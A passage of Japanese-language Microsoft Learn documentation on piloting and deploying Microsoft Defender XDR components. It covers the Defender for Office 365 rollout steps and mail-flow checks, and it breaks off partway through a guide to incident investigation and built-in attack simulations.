- [偵察アラート](https://learn.microsoft.com/ja-jp/defender-for-identity/reconnaissance-alerts)
- [侵害された資格情報アラート](https://learn.microsoft.com/ja-jp/defender-for-identity/compromised-credentials-alerts)
- [横移動アラート](https://learn.microsoft.com/ja-jp/defender-for-identity/lateral-movement-alerts)
- [ドメイン支配アラート](https://learn.microsoft.com/ja-jp/defender-for-identity/domain-dominance-alerts)
- [流出アラート](https://learn.microsoft.com/ja-jp/defender-for-identity/exfiltration-alerts)
- [ユーザー アカウントを調査する](https://learn.microsoft.com/ja-jp/defender-for-identity/investigate-a-user)
- [コンピューターを調査する](https://learn.microsoft.com/ja-jp/defender-for-identity/investigate-a-computer)
- [横方向の移動パスを調査する](https://learn.microsoft.com/ja-jp/defender-for-identity/investigate-lateral-movement-path)
- [エンティティを調査する](https://learn.microsoft.com/ja-jp/defender-for-identity/investigate-entity)

### SIEM 統合

Defender for Identity を、[Defender ポータル](https://learn.microsoft.com/ja-jp/defender-xdr/isoc-overview)の統合セキュリティ操作用のMicrosoft Sentinelと統合することも、一般的なセキュリティ情報とイベント管理 (SIEM) サービスと統合して、接続されたアプリからのアラートとアクティビティの一元的な監視を可能にすることもできます。 Microsoft Sentinelを使用すると、organization全体のセキュリティ イベントをより包括的に分析し、プレイブックを構築して効果的かつ即時に対応できます。

DefenderポータルはMicrosoft Sentinelとの統合セキュリティ運用をサポートし、Defender for Identityを含むDefenderからの信号をMicrosoft Sentinelに届けます。

詳細については、以下を参照してください:

- [Microsoft Defender ポータルにMicrosoft Sentinelを接続する](https://learn.microsoft.com/ja-jp/azure/sentinel/microsoft-sentinel-onboard)
- [一般的な SIEM 統合](https://learn.microsoft.com/ja-jp/cloud-app-security/siem)
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/pilot-deploy-defender-office-365"} -->
## Defender for Office 365 を試験導入して展開するにはどうすればよいですか? - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-office-365
- Summary: 運用環境の Microsoft 365 テナントでOffice 365のMicrosoft Defenderをパイロットして展開する方法。

この記事では、organizationでのOffice 365のMicrosoft Defenderのパイロットとデプロイのワークフローについて説明します。 これらの推奨を活用して、Microsoft Defender for Office 365を個別のサイバーセキュリティツールとして、またはMicrosoft Defenderのエンドツーエンドソリューションの一部としてオンボーディングできます。

この記事では、運用環境の Microsoft 365 テナントがあり、この環境でOffice 365のMicrosoft Defenderをパイロットして展開していることを前提としています。 この方法では、パイロット中に構成した設定とカスタマイズが、完全なデプロイに対して維持されます。

Defender for Office 365は、侵害によるビジネス上の損害を防止または軽減することで、ゼロ トラスト アーキテクチャに貢献します。 詳細については、Microsoft ゼロ トラスト導入フレームワークの[侵害によるビジネス上の損害の防止または軽減](https://learn.microsoft.com/ja-jp/security/zero-trust/adopt/prevent-reduce-business-damage-breach)に関する記事を参照してください。

ヒント

Microsoft Teamsの保護の構成については、次の記事を参照してください。

- [Microsoft Defender for Office 365 Plan 2 の Microsoft Teams サポート](https://learn.microsoft.com/ja-jp/defender-office-365/mdo-support-teams-about)
- [Office 365 プラン 2 のMicrosoft DefenderでMicrosoft Teams保護をすばやく構成する](https://learn.microsoft.com/ja-jp/defender-office-365/mdo-support-teams-quick-configure)
- [Office 365のMicrosoft Defenderでの Teams 保護のセキュリティ操作ガイド](https://learn.microsoft.com/ja-jp/defender-office-365/mdo-support-teams-sec-ops-guide)

### Microsoft Defenderのエンドツーエンド展開

これは、インシデントの調査や対応など、Microsoft Defender XDRのコンポーネントのデプロイに役立つシリーズの 6 の記事 3 です。

[Image: Microsoft Defender XDR のパイロットおよび展開プロセスにおける Microsoft Defender for Office 365 を示す図。]

このシリーズの記事は、エンドツーエンドデプロイの次のフェーズに対応しています。

| 段階 | リンク |
| --- | --- |
| A. パイロットを開始する | [試験運用を開始](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-overview#start-the-pilot) |
| B. Microsoft Defenderコンポーネントのパイロットおよび展開 | - [Defender for Identity をパイロットして展開する](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-identity) - **Defender for Office 365をパイロットして展開する** (この記事)  - [Defender for Endpoint の試験導入と展開](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-endpoint) - [Microsoft Defender for Cloud Apps を試験導入してデプロイする](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-cloud-apps) |
| C. 脅威の調査と対応 | [インシデントの調査と対応を実践する](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-investigate-respond) |

### Defender for Office 365のワークフローをパイロットしてデプロイする

次の図は、IT 環境に製品またはサービスをデプロイするための一般的なプロセスを示しています。

[Image: パイロット、評価、および完全なデプロイ導入フェーズの図。]

まず、製品またはサービスを評価し、organization内でどのように機能するかを評価します。 次に、テスト、学習、カスタマイズのために、運用環境インフラストラクチャの適切な小さなサブセットを使用して、製品またはサービスをパイロットします。 その後、インフラストラクチャ全体または組織全体を対象とするまで、デプロイの対象範囲を段階的に拡大します。

運用環境で Defender for Office 365をパイロットおよび展開するためのワークフローを次に示します。

[Image: Office 365のMicrosoft Defenderをパイロットしてデプロイする手順を示す図。]

次の手順を実行します。

1. パブリック MX レコードを監査して確認する
2. 承認済みドメインの監査
3. 受信コネクタを監査する
4. 評価をアクティブ化する
5. パイロット グループを作成する
6. 保護の構成
7. 機能を試す

デプロイ ステージごとに推奨される手順を次に示します。

| デプロイ段階 | 説明 |
| --- | --- |
| 評価する | Defender for Office 365の製品評価を実行します。 |
| パイロット | パイロット グループに対して手順 1 ~ 7 を実行します。 |
| 全面展開 | 手順 5 でパイロット ユーザー グループを構成するか、パイロットを超えて拡張し、最終的にすべてのユーザー アカウントを含むようにユーザー グループを追加します。 |

### Defender for Office 365アーキテクチャと要件

次の図は、サード パーティの SMTP ゲートウェイまたはオンプレミス統合を含めることができる、Office 365のMicrosoft Defenderのベースライン アーキテクチャを示しています。 ハイブリッド共存シナリオ (つまり、運用メールボックスはオンプレミスとオンラインの両方) では、より複雑な構成が必要であり、この記事や評価ガイダンスでは説明しません。

[Image: Office 365のMicrosoft Defenderのアーキテクチャの図。]

次の表に、この図を示します。

| コールアウト | 説明 |
| --- | --- |
| 1 | 外部送信者のホスト サーバーは、通常、MX レコードのパブリック DNS 参照を実行します。これにより、メッセージを中継するターゲット サーバーが提供されます。 この参照先は、Exchange Online (EXO) 自体、または EXO 経由でリレーするように構成された SMTP ゲートウェイのいずれかです。 |
| 2 | [すべてのクラウド メールボックスの組み込みのセキュリティ機能は](https://learn.microsoft.com/ja-jp/defender-office-365/eop-about) 、受信接続をネゴシエートして検証し、メッセージ ヘッダーとコンテンツを検査して、追加のポリシー、タグ付け、または処理が必要かどうかを判断します。 |
| 3 | Exchange Onlineは、Office 365のMicrosoft Defenderと統合され、より高度な脅威保護、軽減、修復を提供します。 |
| 4 | 悪意がなく、ブロックも隔離もされていないメッセージは処理されて EXO の受信者に配信され、そこで迷惑メール、メールボックス ルール、その他の設定に関連するユーザー設定が評価されて適用されます。 |
| 5 | オンプレミスの Active Directory との統合は、Microsoft Entra Connect を使用して、メール有効なオブジェクトとアカウントを Microsoft Entra ID に同期およびプロビジョニングし、最終的に Exchange Online に反映することで有効にできます。 |
| 6 | オンプレミス環境を統合する場合は、メール関連の属性、設定、構成の管理と管理をサポートするために Exchange サーバーを使用することをお勧めします。 |
| 7 | Microsoft Defender for Office 365は、拡張検知・応答(XDR)のためにMicrosoft Defenderと信号を共有します。 |

オンプレミスの統合は一般的ですが、省略可能です。 環境がクラウド専用の場合は、このガイダンスも有効です。

Defender for Office 365評価または運用パイロットが成功するには、次の前提条件が必要です。

- 現在、すべての受信者メールボックスがExchange Online。
- パブリック MX レコードは、Microsoft 365 またはサードパーティの簡易メール転送プロトコル (SMTP) ゲートウェイに直接解決され、受信外部メールを Microsoft 365 に直接中継します。
- プライマリ 電子メール ドメインは、Exchange Onlineで*権限のある*ドメインとして構成されています。
- 必要に応じて *、ディレクトリ ベースのエッジ ブロッキング* (DBEB) を正常にデプロイして構成しました。 詳細については、「 [Directory-Based Edge ブロッキングを使用して無効な受信者に送信されたメッセージを拒否する」を](https://learn.microsoft.com/ja-jp/exchange/mail-flow-best-practices/use-directory-based-edge-blocking)参照してください。

重要

これらの要件が適用されない場合、またはハイブリッド共存シナリオにまだ存在する場合は、Office 365評価のMicrosoft Defenderには、このガイダンスで完全に説明されていない、より複雑な構成または高度な構成が必要になる可能性があります。

### 手順 1: パブリック MX レコードを監査して確認する

Office 365のMicrosoft Defenderを効果的に評価するには、[すべてのクラウド メールボックスの組み込みのセキュリティ機能を](https://learn.microsoft.com/ja-jp/defender-office-365/eop-about)介して受信外部メールを中継することが重要です。

1. https://admin.microsoft.comの M365 管理 ポータルで、*..を展開します。*必要に応じてすべてを表示し*、[設定] を*展開し、[**ドメイン**] を選択します。 または、[ *ドメイン]* ページに直接移動するには、 https://admin.microsoft.com/Adminportal/Home#/Domainsを使用します。
2. [*ドメイン]* ページで、[チェック] ボックス以外のエントリの任意の場所をクリックして、確認済みのメール ドメインを選択します。
3. 開いたドメインの詳細ポップアップで、[ **DNS レコード** ] タブを選択します。生成され、テナントに割り当てられている MX レコードを書き留めます。
4. 外部 (パブリック) DNS ゾーンにアクセスし、電子メール ドメインに関連付けられているプライマリ MX レコードをチェックします。
    - *パブリック MX レコードが現在割り当てられているアドレス (contoso-com.mail.protection.outlook.com など) と一致している場合は、それ以上のルーティング変更は必要ありません*。
    - パブリック MX レコードが現在サード パーティまたはオンプレミスの SMTP ゲートウェイに解決されている場合は、追加のルーティング構成が必要になる場合があります。
    - パブリック MX レコードが現在オンプレミスの Exchange に解決されている場合でも、一部の受信者メールボックスがまだ EXO に移行されていないハイブリッド モデルに存在する可能性があります。

### 手順 2: 承認済みドメインを監査する

1. https://admin.exchange.microsoft.comの Exchange 管理センター (EAC) で、[*メール フロー*] を展開し、[**承認済みドメイン**] をクリックします。 または、[ *承認済みドメイン* ] ページに直接移動するには、 https://admin.exchange.microsoft.com/#/accepteddomainsを使用します。
2. [ *承認済みドメイン* ] ページで、プライマリ メール ドメインの **[ドメインの種類**] の値を書き留めます。
    - ドメインの種類が **[権限あり**] に設定されている場合、現在、organizationのすべての受信者メールボックスがExchange Onlineに存在すると見なされます。
    - ドメインの種類が **InternalRelay** に設定されている場合でも、一部の受信者メールボックスがまだオンプレミスに存在するハイブリッド モデルに属している可能性があります。

### 手順 3: 受信コネクタを監査する

1. https://admin.exchange.microsoft.comの Exchange 管理センター (EAC) で、[*メール フロー*] を展開し、[**コネクタ**] をクリックします。 または、*[コネクタ]* ページに直接移動するには、https://admin.exchange.microsoft.com/#/connectors を使用します。
2. [ *コネクタ*] ページで、次の設定を使用してコネクタをメモします。
    - **From** 値は、サードパーティの SMTP ゲートウェイに関連付ける可能性がある**パートナー組織**です。
    - **送信元**の値が**自組織**となっている場合、まだハイブリッド環境にあることを示している可能性があります。

### 手順 4: 評価をアクティブにする

この手順を使用して、Microsoft Defender ポータルからOffice 365評価のためにMicrosoft Defenderをアクティブ化します。

詳細については、「[Office 365のMicrosoft Defenderを試す」を](https://learn.microsoft.com/ja-jp/defender-office-365/try-microsoft-defender-for-office-365)参照してください。

1. https://security.microsoft.comのMicrosoft Defender ポータルで、[*Email &コラボレーション*] を展開し&gt;**[ポリシー] & ルール**を選択し&gt;**[脅威ポリシー**] を選択し&gt; [*その他*] セクションまで下にスクロールして、[**評価モード**] を選択します。 または、[ *評価モード* ] ページに直接移動するには、 https://security.microsoft.com/atpEvaluationを使用します。
2. [ *評価モード* ] ページで、[ **評価の開始**] をクリックします。

    [Image: [評価モード] ページと [評価の開始] ボタンをクリックするスクリーンショット。]
3. [ *保護を有効にする* ] ダイアログで、[ **いいえ、レポートのみを表示する**] を選択し、[ **続行**] をクリックします。

    [Image: [保護を有効にする] ダイアログと [いいえ、レポートのみを選択する] オプションのスクリーンショット。]
4. [ *含めるユーザーの選択* ] ダイアログで、[ **すべてのユーザー**] を選択し、[ **続行**] をクリックします。

    [Image: [含めるユーザーの選択] ダイアログと、選択する [すべてのユーザー] オプションのスクリーンショット。]
5. [ *メール フローの理解に役立つ* ] ダイアログで、ドメインの MX レコードの検出に基づいて、次のいずれかのオプションが自動的に選択されます。

    - **私はMicrosoft Exchange Onlineのみを使用**しています:ドメインの MX レコードは Microsoft 365 を指しています。 構成するものは何も残っていないので、[ **完了**] をクリックします。

        [Image: 「Microsoft Exchange Online のみを使用しています」オプションが選択されている「メール フローの把握にご協力ください」ダイアログのスクリーンショット。]
    - **サード パーティまたはオンプレミスのサービス プロバイダーを使用**しています:今後の画面で、そのソリューションからのメールを受け入れる受信コネクタと共にベンダー名を選択します。 また、サード パーティの保護サービスまたはデバイスからの受信メッセージのスパム フィルター処理をスキップするExchange Onlineメール フロー ルール (トランスポート ルールとも呼ばれます) が必要かどうかを決定します。 完了したら、 **[完了]** をクリックします。

### 手順 5: パイロット グループを作成する

Office 365のMicrosoft Defenderをパイロットする場合は、organization全体のポリシーを有効にして適用する前に、特定のユーザーをパイロットすることを選択できます。 配布グループを作成すると、デプロイ プロセスの管理に役立ちます。 たとえば、*Defender for Office 365 ユーザー - Standard Protection*、*Defender for Office 365 ユーザー - Strict Protection*、*Defender for Office 365 ユーザー - Custom Protection*、*Defender for Office 365 ユーザー - Exceptions* などのグループを作成します。

"Standard" と "Strict" がこれらのグループに使用される用語である理由は明らかではないかもしれませんが、Defender for Office 365 セキュリティ プリセットの詳細を調べると明らかになります。 「custom」グループと「exceptions」グループは名前を見れば意味は明らかです。また、ほとんどのユーザーは *standard* と *strict* に該当するはずですが、custom グループと exceptions グループは、リスク管理に関する有益なデータを収集するのに役立ちます。

配布グループは、Exchange Onlineで直接作成および定義することも、オンプレミスの Active Directoryから同期することもできます。

1. 受信者管理者ロールが付与されているか、グループ管理アクセス許可が委任されているアカウントを使用して、https://admin.exchange.microsoft.comで Exchange 管理 Center (EAC) にサインインします。
2. **[Recipients**&gt;**Groups**] に移動します。

    [Image: [グループ] メニュー項目のスクリーンショット。]
3. [ **グループ** ] ページで、[ [Image: グループ の追加] アイコンを選択します。]**グループを追加します**。

    [Image: [グループの追加] オプションのスクリーンショット。]
4. [グループの種類] で [ **配布**] を選択し、[ **次へ**] をクリックします。

    [Image: [グループの種類の選択] セクションのスクリーンショット。]
5. グループに **[名前]** とオプションの **[説明**] を指定し、[次へ] をクリックします。

    [Image: [基本のセットアップ] セクションのスクリーンショット。]
6. 残りのページで、所有者を割り当て、グループにメンバーを追加し、メール アドレス、参加/出発制限、およびその他の設定を設定します。

### 手順 6: 保護を構成する

Defender for Office 365の一部の機能は既定で構成され、有効になっていますが、セキュリティ操作では、既定から保護のレベルを上げることが必要な場合があります。

一部の機能 *はまだ構成されていません* 。 保護を構成するには、次のオプションがあります (後で簡単に変更できます)。

- **ユーザーを事前設定されたセキュリティ ポリシーに割り当てる**: すべての機能に対して一貫したレベルの保護をすばやく割り当てるには、事前設定された [セキュリティ ポリシー](https://learn.microsoft.com/ja-jp/defender-office-365/preset-security-policies) を使用することをお勧めします。 **Standard**または**厳密な**保護から選択できます。 Standardと Strict の設定については、こちらの表を参照[してください](https://learn.microsoft.com/ja-jp/defender-office-365/recommended-settings-for-eop-and-office365)。 Standardと Strict の違いを次の表にまとめ[ます](https://learn.microsoft.com/ja-jp/defender-office-365/preset-security-policies#policy-settings-in-preset-security-policies)。

    事前設定されたセキュリティ ポリシーの利点は、データセンター内の監視に基づいて Microsoft の推奨設定を使用して、ユーザーのグループをできるだけ迅速に保護することです。 新しい保護機能が追加され、セキュリティ環境が変化すると、事前設定されたセキュリティ ポリシーの設定が推奨設定に自動的に更新されます。

    既定のセキュリティ ポリシーの欠点は、既定のセキュリティ ポリシーのセキュリティ設定を実質的にカスタマイズできないことです (たとえば、アクションを配信から迷惑メールから検疫に変更したり、その逆に変更したりすることはできません)。 例外は、 [ユーザー偽装とドメイン偽装保護](https://learn.microsoft.com/ja-jp/defender-office-365/anti-phishing-policies-about#impersonation-settings-in-anti-phishing-policies-in-microsoft-defender-for-office-365)のエントリと省略可能な例外であり、手動で構成する必要があります。

    また、事前設定されたセキュリティ ポリシーは、カスタム ポリシーの前 *に常に* 適用されます。 そのため、カスタム ポリシーを作成して使用する場合は、それらのカスタム ポリシーのユーザーを事前設定されたセキュリティ ポリシーから除外する必要があります。
- ***カスタム*保護ポリシーの構成**: 環境を自分で構成する場合は、「[クラウド組織の推奨メールとコラボレーションの脅威ポリシー設定](https://learn.microsoft.com/ja-jp/defender-office-365/recommended-settings-for-eop-and-office365)」の既定の設定、Standard、および厳密な設定を比較します。 カスタム ビルドが逸脱した場所のスプレッドシートを保持します。

    [構成アナライザー](https://learn.microsoft.com/ja-jp/defender-office-365/configuration-analyzer-for-security-policies)を使用して、カスタム ポリシーの設定を Standard 値と Strict 値と比較することもできます。

事前設定されたセキュリティ ポリシーとカスタム ポリシーの選択の詳細については、「 [保護ポリシー戦略を決定](https://learn.microsoft.com/ja-jp/defender-office-365/mdo-deployment-guide#determine-your-protection-policy-strategy)する」を参照してください。

#### 事前設定されたセキュリティ ポリシーを割り当てる

事前設定された *セキュリティ ポリシー* から始めて、評価の一部として特定のパイロット ユーザーまたは定義済みのグループに割り当てることをお勧めします。 事前設定されたポリシーは、ベースライン**Standard**保護テンプレートまたはより積極的な**厳格**な保護テンプレートを提供します。これは個別に割り当てることができます。

たとえば、受信者が、定義された[組み込みの標準保護](https://learn.microsoft.com/ja-jp/defender-office-365/eop-about)グループの*メンバー*である場合、パイロット評価向けに、*すべてのクラウド メールボックスに対する組み込みのセキュリティ機能*の条件を適用できます。 グループ メンバーシップを管理することで、保護を取得または取得しないユーザーを特定します。

同様に、受信者が定義済みの Defender for Office 365 Standard Protection グループの*メンバー*である場合は、パイロット評価に *Defender for Office 365条件を*適用することもできます。 グループ メンバーシップを管理することで、保護を取得または取得しないユーザーを特定します。

完全な手順については、「[Microsoft Defender ポータルを使用してStandardおよび厳密な事前設定されたセキュリティ ポリシーをユーザーに割り当てる」を](https://learn.microsoft.com/ja-jp/defender-office-365/preset-security-policies#use-the-microsoft-defender-portal-to-assign-standard-and-strict-preset-security-policies-to-users)参照してください。

#### カスタム保護ポリシーを構成する

定義済みの*Standard*または *Strict* Defender for Office 365 ポリシー テンプレートを使用すると、パイロット ユーザーに推奨されるベースライン保護が提供されます。 ただし、評価の一環としてカスタム保護ポリシーを構築して割り当てることもできます。

「事前設定されたセキュリティ ポリシーやその他のポリシーの優先順位」で説明されているように、これらの保護ポリシーが適用および適用されるときに適用される*優先順位*に注意することが[重要](https://learn.microsoft.com/ja-jp/defender-office-365/preset-security-policies#order-of-precedence-for-preset-security-policies-and-other-policies)です。

[「保護ポリシーの構成」](https://learn.microsoft.com/ja-jp/defender-office-365/mdo-deployment-guide#step-2-configure-protection-policies)の説明と表は、構成する必要がある内容に関する便利なリファレンスです。

### 手順 7: 機能を試す

パイロットの設定と構成が完了したら、Microsoft 365 のMicrosoft Defenderに固有のレポート、監視、攻撃のシミュレーション ツールについて理解を深めるのに役立ちます。

| 能力 | 説明 | 詳細情報 |
| --- | --- | --- |
| 脅威エクスプローラー | 脅威エクスプローラーは、セキュリティ運用チームが脅威を調査して対応するのに役立つ、ほぼリアルタイムの強力なツールであり、検出されたマルウェアやフィッシングに関する情報をOffice 365のメールやファイルに表示したり、organizationに対するその他のセキュリティ上の脅威やリスクを表示したりできます。 | [脅威エクスプローラーについて](https://learn.microsoft.com/ja-jp/defender-office-365/threat-explorer-real-time-detections-about) |
| 攻撃シミュレーション トレーニング | Microsoft Defender ポータルの攻撃シミュレーション トレーニングを使用して、organizationで現実的な攻撃シナリオを実行できます。これは、実際の攻撃が環境に影響を与える前に脆弱なユーザーを特定して見つけるのに役立ちます。 | [攻撃シミュレーション トレーニングの使用を開始する](https://learn.microsoft.com/ja-jp/defender-office-365/attack-simulation-training-get-started) |
| レポート ダッシュボード | 左側のナビゲーション メニューで、[レポート] をクリックし、Email &コラボレーション見出しを展開します。 Email &コラボレーション レポートは、セキュリティの傾向を見つけることに関するレポートであり、その中には、アクションを実行できる ([送信に移動] などのボタンを使用する)、傾向を示すその他のレポートがあります。 これらのメトリックは自動的に生成されます。 | [Microsoft Defender ポータルで電子メール セキュリティ レポートを表示する](https://learn.microsoft.com/ja-jp/defender-office-365/reports-email-security)[Microsoft Defender ポータルで Defender for Office 365 レポートを表示する](https://learn.microsoft.com/ja-jp/defender-office-365/reports-defender-for-office-365) |

### SIEM 統合

Defender for Office 365をMicrosoft Sentinelまたは一般的なセキュリティ情報とイベント管理 (SIEM) サービスと統合して、接続されたアプリからのアラートとアクティビティを一元的に監視できます。 Microsoft Sentinelを使用すると、organization全体のセキュリティ イベントをより包括的に分析し、プレイブックを構築して効果的かつ即時に対応できます。

[Image: SIEM 統合を使用したOffice 365のMicrosoft Defenderのアーキテクチャを示す図。]

Microsoft Sentinelには、Defender for Office 365 コネクタが含まれています。 詳細については、「[Office 365のMicrosoft Defenderからアラートを接続する](https://learn.microsoft.com/ja-jp/azure/sentinel/connect-office-365-advanced-threat-protection)」を参照してください。

Office 365のMicrosoft Defenderは、[Office 365 Activity Management API](https://learn.microsoft.com/ja-jp/office/office-365-management-api/office-365-management-activity-api-reference) を使用して他の SIEM ソリューションに統合することもできます。 汎用 SIEM システムとの統合の詳細については、「 [汎用 SIEM 統合](https://learn.microsoft.com/ja-jp/cloud-app-security/siem)」を参照してください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/pilot-deploy-investigate-respond"} -->
## Microsoft Defenderでのインシデントの調査と対応 - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-investigate-respond
- Summary: 攻撃シミュレーションやチュートリアルを順に進め、その後Microsoft Defenderを使って自動調査や高度なハンティングでインシデントを調査・対応しましょう。

この記事では、攻撃シミュレーションやチュートリアルを用いたインシデント作成のプロセスと、Microsoft Defenderを活用して調査・対応する方法を概説します。 このプロセスを開始する前に、[Microsoft Defender のパイロットおよびデプロイ](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-overview)のための全体的なプロセスを確認し、Microsoft Defender の一部コンポーネントに対して少なくともパイロットを実施していることを確認してください。

Microsoft Defenderのインシデントとは、攻撃のストーリーを構成する関連するアラートと関連データの集合体です。 Microsoft 365 サービスおよびアプリは、疑わしい、または悪意のあるイベントやアクティビティを検出した場合にアラートを作成します。 個々のアラートは、完了した攻撃、または進行中の攻撃に関する貴重な手がかりとなります。 ただし、攻撃は通常、デバイス、ユーザー、メールボックスなどの異なる種類のエンティティに対抗してさまざまな技術を採用しています。 その結果、テナント内の複数のエンティティに複数のアラートが表示されます。

注:

セキュリティ分析とインシデント対応を初めて使用する場合は、最初の [インシデントへの対応に関するチュートリアル](https://learn.microsoft.com/ja-jp/defender-xdr/respond-first-incident-365-defender) を参照して、分析、修復、インシデント後のレビューの一般的なプロセスのガイド付きツアーを入手してください。

### Microsoft Defenderのエンドツーエンド展開

これは、インシデントの調査や対応など、Microsoft Defender XDRのコンポーネントのデプロイに役立つシリーズの 6/6 の記事です。

[Image: パイロットおよび展開 Microsoft Defender XDR プロセスにおけるインシデント調査および対応を示す図。]

このシリーズの記事は、エンドツーエンドデプロイの次のフェーズに対応しています。

| 段階 | リンク |
| --- | --- |
| A. パイロットを開始する | [パイロットを開始する](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-overview#start-the-pilot) |
| B. Microsoft Defender コンポーネントを試験導入して展開する | - [Defender for Identityをパイロットし展開する](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-identity) - [Defender for Office 365 を試験導入して展開する](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-office-365) - [Defender for Endpointをパイロットおよび展開する](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-endpoint) - [Microsoft Defender for Cloud Apps のパイロットおよび展開](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-cloud-apps) |
| C. 脅威の調査と対応 | **インシデント調査と対応の実務** (この記事) |

パイロットおよび展開の間、いつでもMicrosoft Defenderのインシデント対応および自動調査・修復機能をテストできます。シミュレート攻撃を組み合わせたインシデントを作成し、Microsoft Defenderポータルを使って調査・対応を行うことができます。

### Microsoft Defenderを用いたインシデント調査および対応のワークフロー

運用環境でMicrosoft Defender XDRを使用してインシデントを調査して対応するためのワークフローを次に示します。

[Image: インシデント調査と対応の手順を示す図。]

次の手順を実行します。

1. 敵対者とそのインフラを特定するための脅威インテリジェンスを収集する
2. Microsoft Defender ポータルで攻撃をシミュレートする
3. インシデントの優先順位をつける
4. インシデントを管理する
5. アクションセンターで自動化された調査と対応を検証する
6. 高度なハンティングを使用する

### 手順 1. 脅威インテリジェンスを収集して敵対者とそのインフラストラクチャを特定する

Microsoft Defender XDRにおけるMicrosoft Threat Intelligenceは、侵害の指標(IOC)、脅威調査、Microsoftの専門家やその他の情報源からの分析を提供します。 脅威インテリジェンスの記事を確認したり、脅威アクター、脆弱性、その他の指標を検索して調査を支えることができます。 記事を読んだり、脅威アクター、脆弱性、その他の IOC を検索して、調査する可能性のある脅威の種類に関する分析情報を得ることができます。

- インジケーター検索の実施方法や脅威・敵対者情報の収集方法については、以下をご覧ください: [チュートリアル:脅威インテリジェンスを収集し、インフラチェーンを実行](https://learn.microsoft.com/ja-jp/defender-xdr/gathering-threat-intelligence-and-infrastructure-chaining)
- 脆弱性インテリジェンスを収集するための指標検索の方法に関するチュートリアルは、以下をご覧ください [:Teacher: Collect vulnerability Intelligence(脆弱性インテリジェンスを収集する)](https://learn.microsoft.com/ja-jp/defender-xdr/gathering-vulnerability-intelligence)

詳細については、[Microsoft Defender XDR における Microsoft Threat Intelligence](https://learn.microsoft.com/ja-jp/defender-xdr/defender-threat-intelligence)をご覧ください

### 手順 2. Microsoft Defender ポータルで攻撃をシミュレートする

Microsoft Defender ポータルには、パイロット環境に対するシミュレートされた攻撃を作成するための機能が組み込まれています。

- Office 365 用 Microsoft Defender XDR の[攻撃シミュレーショントレーニング](https://security.microsoft.com/attacksimulator)。

    Microsoft Defender ポータルで、[**Email &コラボレーション &gt; 攻撃シミュレーション トレーニング**] を選択します。
- Microsoft Defender XDR for Endpoint の[攻撃チュートリアルとシミュレーション](https://security.microsoft.com/tutorials/simulations)。

    [Microsoft Defender ポータル](https://go.microsoft.com/fwlink/p/?linkid=2077139)で、[**エンドポイント] &gt; [チュートリアル] & シミュレーションを選択します**。

#### Defender for Office 365攻撃シミュレーション トレーニング

Microsoft 365 E5 の Defender for Office 365 または Microsoft Defender for Office 365 Plan 2 には、フィッシング攻撃向けの攻撃シミュレーション トレーニングが含まれています。 基本的な手順は次のとおりです。

1. シミュレーションを作成する

    新しいシミュレーションの作成と起動方法については、「 [フィッシング攻撃をシミュレートする](https://learn.microsoft.com/ja-jp/defender-office-365/attack-simulation-training-simulations)」をご覧ください。
2. ペイロードを作成する

    シミュレーション内で使用するためのペイロード作成方法のステップバイステップの手順については、「 [攻撃シミュレーション訓練用のカスタムペイロードを作成](https://learn.microsoft.com/ja-jp/defender-office-365/attack-simulation-training-payloads)」をご覧ください。
3. 分析情報の取得

    報告で洞察を得るためのステップバイステップの手順については、「 [攻撃シミュレーショントレーニングを通じて洞察を得る](https://learn.microsoft.com/ja-jp/defender-office-365/attack-simulation-training-insights)」をご覧ください。

詳細については、「 [シミュレーション](https://learn.microsoft.com/ja-jp/defender-office-365/attack-simulation-training-get-started#simulations)」を参照してください。

#### Defender for Endpoint 攻撃のチュートリアル & シミュレーション

Microsoft の Defender for Endpoint シミュレーションを次に示します。

- ドキュメントがバックドアをドロップする
- 自動調査 (バックドア)

サード パーティのソースからの追加のシミュレーションがあります。 チュートリアルのセットもあります。

シミュレーションまたはチュートリアルごとに、次の手順を実行します。

1. 提供されている対応するウォークスルー ドキュメントをダウンロードして読みます。
2. シミュレーション ファイルをダウンロードします。 ファイルまたはスクリプトをテスト デバイスにダウンロードすることもできますが、必須ではありません。
3. チュートリアル ドキュメントの指示に従って、テスト デバイスでシミュレーション ファイルまたはスクリプトを実行します。

詳細については、「[シミュレートされた攻撃によるエクスペリエンス Microsoft Defender for Endpoint](https://learn.microsoft.com/ja-jp/defender-endpoint/attack-simulations)」を参照してください。

### 分離されたドメイン コントローラーとクライアント デバイスを使用して攻撃をシミュレートする (省略可能)

このオプションのインシデント対応演習では、PowerShell スクリプトを使用して分離されたActive Directory Domain Services (AD DS) ドメイン コントローラーと Windows デバイスに対する攻撃をシミュレートし、インシデントを調査、修復、解決します。

まず、パイロット環境にエンドポイントを追加する必要があります。

#### パイロット環境エンドポイントを追加する

まず、分離された AD DS ドメイン コントローラーと Windows デバイスをパイロット環境に追加する必要があります。

1. パイロット環境のテナントが[Microsoft Defenderを有効にし](https://learn.microsoft.com/ja-jp/defender-xdr/m365d-enable#confirm-that-the-service-is-on)ているか確認してください。
2. ドメイン コントローラーが次の状態であることを確認してください:

    - 2008 R2 以降のバージョンWindows Server実行します。
    - [Microsoft Defender for Identity](https://learn.microsoft.com/ja-jp/azure/security-center/security-center-wdatp)にレポートし、[リモート管理](https://learn.microsoft.com/ja-jp/windows-server/administration/server-manager/configure-remote-management-in-server-manager)を有効にしています。
    - [Microsoft Defender for IdentityとMicrosoft Defender for Cloud Apps統合が](https://learn.microsoft.com/ja-jp/cloud-app-security/mdi-integration)有効になっています。
    - テスト ユーザーがテスト ドメインに作成されている。 管理者レベルのアクセス許可は必要ありません。
3. お使いのテスト デバイスが次の条件を満たしていることを確認します。

